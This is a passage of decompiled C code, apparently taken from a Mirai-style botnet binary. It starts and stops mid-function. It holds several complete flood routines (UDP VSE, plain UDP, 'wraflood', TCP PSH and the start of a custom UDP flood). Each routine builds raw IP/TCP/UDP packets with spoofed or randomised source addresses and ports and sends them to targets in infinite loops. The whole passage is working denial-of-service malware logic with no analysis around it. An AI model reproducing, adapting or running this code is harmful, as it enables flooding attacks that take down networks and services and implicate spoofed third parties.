  sVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_3c[0] = 1;
    iVar19 = setsockopt(__fd,0,3,local_3c,4);
    if (iVar19 != -1) {
      for (local_3c[0] = 0; local_3c[0] < (int)(param_1 & 0xff); local_3c[0] = local_3c[0] + 1) {
        rand();
        lVar25 = (long)local_3c[0];
        puVar24 = (undefined1 *)calloc(0xffff,1);
        *puVar24 = 0x45;
        *(undefined1 **)((long)pvVar23 + lVar25 * 8) = puVar24;
        puVar24[1] = uVar1;
        *(undefined2 *)(puVar24 + 2) = 0x3c00;
        puVar24[8] = uVar2;
        *(ushort *)(puVar24 + 4) = CONCAT11((char)sVar4,(char)((ushort)sVar4 >> 8));
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar24 + 6) = 0x40;
        }
        *(uint *)(puVar24 + 0x18) = (uint)(ushort)((ushort)iVar16 << 8 | (ushort)iVar16 >> 8);
        puVar24[9] = 6;
        *(int *)(puVar24 + 0xc) = iVar18;
        *(undefined2 *)(puVar24 + 0x28) = 0x402;
        *(undefined4 *)(puVar24 + 0x10) = *(undefined4 *)(param_2 + 0x10 + lVar25 * 0x18);
        *(ushort *)(puVar24 + 0x14) = CONCAT11((char)sVar5,(char)((ushort)sVar5 >> 8));
        *(ushort *)(puVar24 + 0x16) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(ushort *)(puVar24 + 0x20) =
             (uVar12 & 1) << 8 | 0xa0 | (uVar11 & 1) << 9 | (uVar10 & 1) << 10 | (uVar9 & 1) << 0xb
             | (uVar8 & 1) << 0xc | (uVar7 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar24 + 0x20) & 0xc00f;
        uVar13 = rand_next();
        *(undefined4 *)(puVar24 + 0x2c) = 0xa080204;
        sVar14 = (uVar13 & 0xf) + 0x578;
        *(ushort *)(puVar24 + 0x2a) = CONCAT11((char)sVar14,(char)((ushort)sVar14 >> 8));
        uVar20 = rand_next();
        *(undefined4 *)(puVar24 + 0x30) = uVar20;
        *(undefined8 *)(puVar24 + 0x34) = 0x603030100000000;
      }
      local_74 = (char)uVar7;
      do {
        for (local_3c[0] = 0; local_3c[0] < (int)(param_1 & 0xff); local_3c[0] = local_3c[0] + 1) {
          __buf = *(void **)((long)pvVar23 + (long)local_3c[0] * 8);
          lVar25 = (long)local_3c[0] * 0x18 + param_2;
          if (*(byte *)(lVar25 + 0x14) < 0x20) {
            uVar22 = *(uint *)(lVar25 + 0x10);
            uVar21 = rand_next();
            uVar22 = (uVar21 >> (*(byte *)(param_2 + 0x14 + (long)local_3c[0] * 0x18) & 0x1f)) +
                     (uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                     uVar22 << 0x18);
            *(uint *)((long)__buf + 0x10) =
                 uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                 uVar22 * 0x1000000;
          }
          if (iVar18 == -1) {
            uVar20 = rand_next();
            *(undefined4 *)((long)__buf + 0xc) = uVar20;
          }
          if (sVar4 == -1) {
            uVar15 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar15;
          }
          if (sVar5 == -1) {
            uVar15 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar15;
          }
          if (sVar6 == -1) {
            uVar15 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar15;
          }
          if (iVar16 == 0xffff) {
            uVar20 = rand_next();
            *(undefined4 *)((long)__buf + 0x18) = uVar20;
          }
          if (iVar17 == 0xffff) {
            uVar20 = rand_next();
            *(undefined4 *)((long)__buf + 0x1c) = uVar20;
          }
          if (local_74 != '\0') {
            uVar15 = rand_next();
            *(undefined2 *)((long)__buf + 0x26) = uVar15;
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar15 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 0x24) = 0;
          *(undefined2 *)((long)__buf + 10) = uVar15;
          uVar15 = checksum_tcpudp(__buf,(long)__buf + 0x14,0x2800,0x28);
          *(undefined2 *)((long)__buf + 0x24) = uVar15;
          __addr = (sockaddr *)((long)local_3c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_vse @ 00404174 ----

void attack_udp_vse(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  void *__buf;
  undefined4 uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  short sVar5;
  short sVar6;
  short sVar7;
  undefined2 uVar8;
  int __fd;
  int iVar9;
  uint uVar10;
  uint uVar11;
  void *pvVar12;
  undefined8 uVar13;
  undefined1 *puVar14;
  long lVar15;
  sockaddr *__addr;
  int local_40;
  int local_3c [3];
  
  pvVar12 = calloc((ulong)param_1,8);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  sVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,0);
  sVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar7 = attack_get_opt_int(param_3,param_4,7,0x6987);
  table_unlock_val(2);
  uVar13 = table_retrieve_val(2,local_3c);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_40 = 1;
    iVar9 = setsockopt(__fd,0,3,&local_40,4);
    if (iVar9 != -1) {
      for (local_40 = 0; local_40 < (int)(uint)param_1; local_40 = local_40 + 1) {
        lVar15 = (long)local_40;
        puVar14 = (undefined1 *)calloc(0x80,1);
        *puVar14 = 0x45;
        *(undefined1 **)((long)pvVar12 + lVar15 * 8) = puVar14;
        puVar14[1] = uVar2;
        puVar14[8] = uVar3;
        *(ushort *)(puVar14 + 2) =
             CONCAT11((char)(local_3c[0] + 0x20),(char)((uint)(local_3c[0] + 0x20) >> 8));
        *(ushort *)(puVar14 + 4) = CONCAT11((char)sVar5,(char)((ushort)sVar5 >> 8));
        if (cVar4 != '\0') {
          *(undefined2 *)(puVar14 + 6) = 0x40;
        }
        uVar1 = LOCAL_ADDR;
        puVar14[9] = 0x11;
        *(undefined4 *)(puVar14 + 0x1c) = 0xffffffff;
        *(undefined4 *)(puVar14 + 0xc) = uVar1;
        *(undefined4 *)(puVar14 + 0x10) = *(undefined4 *)(param_2 + 0x10 + lVar15 * 0x18);
        *(ushort *)(puVar14 + 0x14) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(ushort *)(puVar14 + 0x16) = CONCAT11((char)sVar7,(char)((ushort)sVar7 >> 8));
        *(ushort *)(puVar14 + 0x18) =
             CONCAT11((char)(local_3c[0] + 0xc),(char)((uint)(local_3c[0] + 0xc) >> 8));
        util_memcpy(puVar14 + 0x20,uVar13);
      }
      do {
        for (local_40 = 0; local_40 < (int)(uint)param_1; local_40 = local_40 + 1) {
          __buf = *(void **)((long)pvVar12 + (long)local_40 * 8);
          lVar15 = (long)local_40 * 0x18 + param_2;
          if (*(byte *)(lVar15 + 0x14) < 0x20) {
            uVar11 = *(uint *)(lVar15 + 0x10);
            uVar10 = rand_next();
            uVar11 = (uVar10 >> (*(byte *)(param_2 + 0x14 + (long)local_40 * 0x18) & 0x1f)) +
                     (uVar11 >> 0x18 | (uVar11 & 0xff0000) >> 8 | (uVar11 & 0xff00) << 8 |
                     uVar11 << 0x18);
            *(uint *)((long)__buf + 0x10) =
                 uVar11 >> 0x18 | (uVar11 & 0xff0000) >> 8 | (uVar11 & 0xff00) << 8 |
                 uVar11 * 0x1000000;
          }
          if (sVar5 == -1) {
            uVar8 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar8;
          }
          if (sVar6 == -1) {
            uVar8 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar8;
          }
          if (sVar7 == -1) {
            uVar8 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar8;
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar8 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 0x1a) = 0;
          *(undefined2 *)((long)__buf + 10) = uVar8;
          uVar8 = checksum_tcpudp(__buf,(long)__buf + 0x14,*(undefined2 *)((long)__buf + 0x18),
                                  local_3c[0] + 0xc);
          *(undefined2 *)((long)__buf + 0x1a) = uVar8;
          __addr = (sockaddr *)((long)local_40 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,(long)local_3c[0] + 0x20,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_plain @ 00404493 ----

void attack_udp_plain(byte param_1,sockaddr *param_2,undefined1 param_3,undefined8 param_4)

{
  char cVar1;
  short sVar2;
  ushort uVar3;
  ushort uVar4;
  undefined2 uVar5;
  int __fd;
  uint uVar6;
  uint uVar7;
  void *pvVar8;
  void *pvVar9;
  void *pvVar10;
  long lVar11;
  ushort uVar12;
  sockaddr local_48;
  
  pvVar8 = calloc((ulong)param_1,8);
  pvVar9 = calloc((ulong)param_1,4);
  sVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,0,0x1000);
  cVar1 = attack_get_opt_int(param_3,param_4,1,1);
  uVar12 = uVar3 << 8 | uVar3 >> 8;
  local_48.sa_family = 0;
  local_48.sa_data[0] = '\0';
  local_48.sa_data[1] = '\0';
  local_48.sa_data[2] = '\0';
  local_48.sa_data[3] = '\0';
  local_48.sa_data[4] = '\0';
  local_48.sa_data[5] = '\0';
  local_48.sa_data[6] = '\0';
  local_48.sa_data[7] = '\0';
  local_48.sa_data[8] = '\0';
  local_48.sa_data[9] = '\0';
  local_48.sa_data[10] = '\0';
  local_48.sa_data[0xb] = '\0';
  local_48.sa_data[0xc] = '\0';
  local_48.sa_data[0xd] = '\0';
  if (uVar3 == 0xffff) {
    uVar12 = rand_next();
  }
  lVar11 = 0;
  while( true ) {
    if ((int)(uint)param_1 <= (int)lVar11) {
      do {
        for (lVar11 = 0; (int)lVar11 < (int)(uint)param_1; lVar11 = lVar11 + 1) {
          pvVar10 = *(void **)((long)pvVar8 + lVar11 * 8);
          if (cVar1 != '\0') {
            rand_str(pvVar10,uVar4);
          }
          send(*(int *)((long)pvVar9 + lVar11 * 4),pvVar10,(ulong)uVar4,0x4000);
        }
      } while( true );
    }
    pvVar10 = calloc(0xffff,1);
    *(void **)((long)pvVar8 + lVar11 * 8) = pvVar10;
    uVar5 = CONCAT11((char)sVar2,(char)((ushort)sVar2 >> 8));
    if (sVar2 == -1) {
      uVar5 = rand_next();
    }
    *(undefined2 *)param_2->sa_data = uVar5;
    __fd = socket(2,2,0x11);
    *(int *)((long)pvVar9 + lVar11 * 4) = __fd;
    if (__fd == -1) break;
    local_48.sa_data._0_2_ = uVar12;
    local_48.sa_family = 2;
    local_48.sa_data._2_4_ = 0;
    bind(__fd,&local_48,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar7._0_2_ = param_2[1].sa_family;
      uVar7._2_1_ = param_2[1].sa_data[0];
      uVar7._3_1_ = param_2[1].sa_data[1];
      uVar6 = rand_next();
      uVar7 = (uVar6 >> (param_2[1].sa_data[2] & 0x1fU)) +
              (uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 << 0x18);
      *(uint *)(param_2->sa_data + 2) =
           uVar7 >> 0x18 | (uVar7 & 0xff0000) >> 8 | (uVar7 & 0xff00) << 8 | uVar7 * 0x1000000;
    }
    lVar11 = lVar11 + 1;
    connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_wraflood @ 0040467c ----

void attack_wraflood(ulong param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  void *__buf;
  undefined1 uVar1;
  char cVar2;
  byte bVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  short sVar9;
  short sVar10;
  short sVar11;
  undefined2 uVar12;
  int iVar13;
  int iVar14;
  int iVar15;
  int iVar16;
  int __fd;
  int iVar17;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  uint uVar21;
  undefined4 uVar22;
  void *pvVar23;
  undefined1 *puVar24;
  ulong uVar25;
  long lVar26;
  undefined4 *puVar27;
  undefined4 *puVar28;
  sockaddr *__addr;
  byte bVar29;
  int local_a8;
  undefined8 local_a1;
  undefined4 uStack_99;
  char cStack_95;
  char cStack_94;
  char cStack_93;
  char cStack_92;
  undefined1 uStack_91;
  undefined7 local_90;
  undefined1 uStack_89;
  undefined4 local_88 [9];
  undefined4 local_64 [13];
  
  bVar29 = 0;
  rand_init();
  pvVar23 = calloc(param_1 & 0xff,8);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  sVar9 = attack_get_opt_int(param_3,param_4,3,0xffff);
  iVar13 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar2 = attack_get_opt_int(param_3,param_4,5,0);
  sVar10 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar11 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar14 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar3 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar8 = attack_get_opt_int(param_3,param_4,0x10,0);
  attack_get_opt_int(param_3,param_4,1,0);
  iVar16 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_a8 = 1;
    iVar17 = setsockopt(__fd,0,3,&local_a8,4);
    if (iVar17 != -1) {
      uVar18 = (uint)param_1 & 0xff;
      for (local_a8 = 0; local_a8 < (int)uVar18; local_a8 = local_a8 + 1) {
        lVar26 = (long)local_a8;
        puVar24 = (undefined1 *)calloc(0x5e6,1);
        *puVar24 = 0x45;
        *(undefined1 **)((long)pvVar23 + lVar26 * 8) = puVar24;
        puVar24[1] = uVar1;
        *(undefined2 *)(puVar24 + 2) = 0x4000;
        *(undefined2 *)(puVar24 + 6) = 0x40;
        *(ushort *)(puVar24 + 4) = CONCAT11((char)sVar9,(char)((ushort)sVar9 >> 8));
        if ((char)iVar13 == '\0') {
          uVar25 = rand_next();
          iVar13 = (int)((uVar25 & 0xffffffff) % 0x1f) + 100;
        }
        puVar24[8] = (char)iVar13;
        if (cVar2 != '\0') {
          *(undefined2 *)(puVar24 + 6) = 0x40;
        }
        puVar24[9] = 6;
        *(uint *)(puVar24 + 0x18) = (uint)(ushort)((ushort)iVar14 << 8 | (ushort)iVar14 >> 8);
        *(int *)(puVar24 + 0xc) = iVar16;
        uVar22 = *(undefined4 *)(param_2 + 0x10 + (long)local_a8 * 0x18);
        puVar27 = &DAT_0047f080;
        puVar28 = local_64;
        for (lVar26 = 0xb; lVar26 != 0; lVar26 = lVar26 + -1) {
          *puVar28 = *puVar27;
          puVar27 = puVar27 + (ulong)bVar29 * -2 + 1;
          puVar28 = puVar28 + (ulong)bVar29 * -2 + 1;
        }
        puVar27 = &DAT_0047f0c0;
        puVar28 = local_88;
        for (lVar26 = 9; lVar26 != 0; lVar26 = lVar26 + -1) {
          *puVar28 = *puVar27;
          puVar27 = puVar27 + (ulong)bVar29 * -2 + 1;
          puVar28 = puVar28 + (ulong)bVar29 * -2 + 1;
        }
        *(undefined4 *)(puVar24 + 0x10) = uVar22;
        *(ushort *)(puVar24 + 0x14) = CONCAT11((char)sVar10,(char)((ushort)sVar10 >> 8));
        *(ushort *)(puVar24 + 0x16) = CONCAT11((char)sVar11,(char)((ushort)sVar11 >> 8));
        puVar24[0x21] =
             (bVar7 & 1) * '\x02' | bVar8 & 1 | (bVar6 & 1) << 2 | (bVar5 & 1) << 3 |
             (bVar4 & 1) << 4 | (bVar3 & 1) << 5 | puVar24[0x21] & 0xc0;
        local_a1 = 0x703030114050402;
        local_90 = 0x204000000;
        uStack_89 = 0;
        uStack_99 = 0xa080101;
        cStack_95 = 0x32;
        cStack_94 = 0xb7;
        cStack_93 = 0x31;
        cStack_92 = 0x58;
        uStack_91 = 0;
        uVar25 = rand_next();
        local_a1._0_4_ = CONCAT13((char)local_88[(uVar25 & 0xffffffff) % 9],(undefined3)local_a1);
        uVar25 = rand_next();
        local_a1 = CONCAT17((char)((uVar25 & 0xffffffff) % 6) + '\x06',(undefined7)local_a1);
        uVar25 = rand_next();
        cStack_95 = (char)((uVar25 & 0xffffffff) % 0xfa) + '\x01';
        uVar25 = rand_next();
        cStack_94 = (char)((uVar25 & 0xffffffff) % 0xfa) + '\x01';
        uVar25 = rand_next();
        cStack_93 = (char)((uVar25 & 0xffffffff) % 0xfa) + '\x01';
        uVar25 = rand_next();
        cStack_92 = (char)((uVar25 & 0xffffffff) % 0xfa) + '\x01';
        uVar25 = rand_next();
        *(undefined8 *)(puVar24 + 0x28) = local_a1;
        *(ulong *)(puVar24 + 0x30) =
             CONCAT17(cStack_92,
                      CONCAT16(cStack_93,CONCAT15(cStack_94,CONCAT14(cStack_95,uStack_99))));
        *(ushort *)(puVar24 + 0x22) =
             CONCAT11((char)*(undefined2 *)(local_64 + (uVar25 & 0xffffffff) % 0xb),
                      (char)((ushort)*(undefined2 *)(local_64 + (uVar25 & 0xffffffff) % 0xb) >> 8));
        *(ulong *)(puVar24 + 0x38) = CONCAT71(local_90,uStack_91);
        puVar24[0x20] = puVar24[0x20] & 0xf | 0xb0;
      }
      do {
        for (local_a8 = 0; local_a8 < (int)uVar18; local_a8 = local_a8 + 1) {
          __buf = *(void **)((long)pvVar23 + (long)local_a8 * 8);
          lVar26 = (long)local_a8 * 0x18 + param_2;
          if (*(byte *)(lVar26 + 0x14) < 0x20) {
            uVar20 = *(uint *)(lVar26 + 0x10);
            uVar19 = rand_next();
            uVar20 = (uVar19 >> (*(byte *)(param_2 + 0x14 + (long)local_a8 * 0x18) & 0x1f)) +
                     (uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                     uVar20 << 0x18);
            *(uint *)((long)__buf + 0x10) =
                 uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                 uVar20 * 0x1000000;
          }
          if (iVar16 == -1) {
            uVar20 = rand_next();
            uVar19 = rand_next();
            uVar21 = rand_next();
            bVar3 = rand_next();
            *(uint *)((long)__buf + 0xc) =
                 (uint)bVar3 | uVar20 & 0xff000000 | uVar19 & 0xff0000 | uVar21 & 0xff00;
          }
          if (sVar9 == -1) {
            uVar12 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar12;
          }
          if (sVar10 == -1) {
            uVar12 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar12;
          }
          if (sVar11 == -1) {
            uVar12 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar12;
          }
          if (iVar14 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((long)__buf + 0x18) = uVar22;
          }
          if (iVar15 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((long)__buf + 0x1c) = uVar22;
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar12 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 10) = uVar12;
          *(undefined2 *)((long)__buf + 0x24) = 0;
          uVar12 = checksum_tcpudp(__buf,(long)__buf + 0x14,0x2c00,0x2c);
          *(undefined2 *)((long)__buf + 0x24) = uVar12;
          __addr = (sockaddr *)((long)local_a8 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,0x40,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcppsh @ 00404c16 ----

void attack_tcppsh(uint param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  void *__buf;
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  char cVar4;
  short sVar5;
  short sVar6;
  short sVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int __fd;
  int iVar19;
  uint uVar20;
  uint uVar21;
  undefined4 uVar22;
  void *pvVar23;
  undefined1 *puVar24;
  long lVar25;
  sockaddr *__addr;
  uint local_98;
  int local_3c [3];
  
  pvVar23 = calloc((ulong)(param_1 & 0xff),8);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  sVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  sVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  sVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar10 = attack_get_opt_int(param_3,param_4,0xd,1);
  uVar11 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  cVar4 = attack_get_opt_int(param_3,param_4,1,1);
  iVar18 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_3c[0] = 1;
    iVar19 = setsockopt(__fd,0,3,local_3c,4);
    if (iVar19 != -1) {
      local_3c[0] = 0;
      local_98 = param_1 & 0xff;
      while (local_3c[0] < (int)local_98) {
        lVar25 = (long)local_3c[0];
        puVar24 = (undefined1 *)calloc(0x5b2,1);
        *puVar24 = 0x45;
        *(undefined1 **)((long)pvVar23 + lVar25 * 8) = puVar24;
        puVar24[1] = uVar1;
        puVar24[8] = uVar2;
        *(ushort *)(puVar24 + 2) =
             CONCAT11((char)(iVar17 + 0x28),(char)((uint)(iVar17 + 0x28) >> 8));
        *(ushort *)(puVar24 + 4) = CONCAT11((char)sVar5,(char)((ushort)sVar5 >> 8));
        if (cVar3 != '\0') {
          *(undefined2 *)(puVar24 + 6) = 0x40;
        }
        puVar24[9] = 6;
        *(uint *)(puVar24 + 0x18) = (uint)(ushort)((ushort)iVar15 << 8 | (ushort)iVar15 >> 8);
        *(int *)(puVar24 + 0xc) = iVar18;
        *(undefined4 *)(puVar24 + 0x10) = *(undefined4 *)(param_2 + 0x10 + lVar25 * 0x18);
        *(ushort *)(puVar24 + 0x14) = CONCAT11((char)sVar6,(char)((ushort)sVar6 >> 8));
        *(ushort *)(puVar24 + 0x16) = CONCAT11((char)sVar7,(char)((ushort)sVar7 >> 8));
        *(ushort *)(puVar24 + 0x20) =
             (uVar13 & 1) << 8 | 0xa0 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar24 + 0x20) & 0xc00f;
        iVar19 = rand();
        local_3c[0] = local_3c[0] + 1;
        *(short *)(puVar24 + 0x22) = (short)((long)iVar19 % 0xffff);
      }
      do {
        for (local_3c[0] = 0; local_3c[0] < (int)local_98; local_3c[0] = local_3c[0] + 1) {
          __buf = *(void **)((long)pvVar23 + (long)local_3c[0] * 8);
          lVar25 = (long)local_3c[0] * 0x18 + param_2;
          if (*(byte *)(lVar25 + 0x14) < 0x20) {
            uVar21 = *(uint *)(lVar25 + 0x10);
            uVar20 = rand_next();
            uVar21 = (uVar20 >> (*(byte *)(param_2 + 0x14 + (long)local_3c[0] * 0x18) & 0x1f)) +
                     (uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 |
                     uVar21 << 0x18);
            *(uint *)((long)__buf + 0x10) =
                 uVar21 >> 0x18 | (uVar21 & 0xff0000) >> 8 | (uVar21 & 0xff00) << 8 |
                 uVar21 * 0x1000000;
          }
          if (iVar18 == -1) {
            uVar22 = rand_next();
            *(undefined4 *)((long)__buf + 0xc) = uVar22;
          }
          if (sVar5 == -1) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar14;
          }
          if (sVar6 == -1) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar14;
          }
          if (sVar7 == -1) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar14;
          }
          if (iVar15 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((long)__buf + 0x18) = uVar22;
          }
          if (iVar16 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((long)__buf + 0x1c) = uVar22;
          }
          if (cVar4 != '\0') {
            rand_str((long)__buf + 0x28,iVar17);
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar14 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 10) = uVar14;
          *(undefined2 *)((long)__buf + 0x24) = 0;
          uVar14 = checksum_tcpudp(__buf,(long)__buf + 0x14,
                                   CONCAT11((char)(iVar17 + 0x14),(char)((uint)(iVar17 + 0x14) >> 8)
                                           ),iVar17 + 0x14);
          *(undefined2 *)((long)__buf + 0x24) = uVar14;
          __addr = (sockaddr *)((long)local_3c[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,(long)iVar17 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_custom @ 004050d7 ----

void attack_udp_custom(byte param_1,sockaddr *param_2,undefined1 param_3,undefined8 param_4)

{
  char cVar1;
  byte bVar2;
  short sVar3;
  short sVar4;
  ushort uVar5;
  undefined2 uVar6;
  uint uVar7;
  int iVar8;
  uint uVar9;
  void *pvVar10;
  void *pvVar11;
  char *__s;
  ulong uVar12;
  ulong uVar13;
  size_t sVar14;
  void *pvVar15;
  undefined2 uVar16;
  char *__buf;
  long lVar17;
  sockaddr local_48;
  
  pvVar10 = calloc((ulong)param_1,8);
  pvVar11 = calloc((ulong)param_1,4);
  sVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  sVar4 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,0,0x200);
  uVar13 = (ulong)uVar7;
  uVar7 = attack_get_opt_int(param_3,param_4,0x1b,1);
  uVar5 = attack_get_opt_int(param_3,param_4,0x1c,1);
  cVar1 = attack_get_opt_int(param_3,param_4,1,1);
  local_48.sa_family = 0;
  local_48.sa_data[0] = '\0';
  local_48.sa_data[1] = '\0';
  local_48.sa_data[2] = '\0';
  local_48.sa_data[3] = '\0';
  local_48.sa_data[4] = '\0';
  local_48.sa_data[5] = '\0';
  local_48.sa_data[6] = '\0';
  local_48.sa_data[7] = '\0';
  local_48.sa_data[8] = '\0';
  local_48.sa_data[9] = '\0';
  local_48.sa_data[10] = '\0';
  local_48.sa_data[0xb] = '\0';
  local_48.sa_data[0xc] = '\0';
  local_48.sa_data[0xd] = '\0';
  __s = (char *)attack_get_opt_str(param_3,param_4,0x1d,0);
  bVar2 = attack_get_opt_int(param_3,param_4,0x1e,0);
  uVar6 = CONCAT11((char)sVar4,(char)((ushort)sVar4 >> 8));
  if (sVar4 == -1) {
    uVar12 = rand_next();
    sVar4 = (short)((uVar12 & 0xffffffff) % 0xfbff) + 0x400;
    uVar6 = CONCAT11((char)sVar4,(char)((ushort)sVar4 >> 8));
  }
  if (__s == (char *)0x0) {
    if (((short)uVar7 != 1) || (uVar5 != 1)) {
      uVar13 = rand_next();
      uVar13 = (ulong)(uVar7 + (int)((uVar13 & 0xffffffff) % (ulong)((uint)uVar5 - (uVar7 & 0xffff))
                                    ));
    }
  }
  else {
    sVar14 = strlen(__s);
    uVar13 = sVar14 & 0xffffffff;
  }
  for (lVar17 = 0; (int)lVar17 < (int)(uint)param_1; lVar17 = lVar17 + 1) {
    pvVar15 = calloc(0xffff,1);
    uVar16 = CONCAT11((char)sVar3,(char)((ushort)sVar3 >> 8));
    *(void **)((long)pvVar10 + lVar17 * 8) = pvVar15;
    if (sVar3 == -1) {
      uVar12 = rand_next();
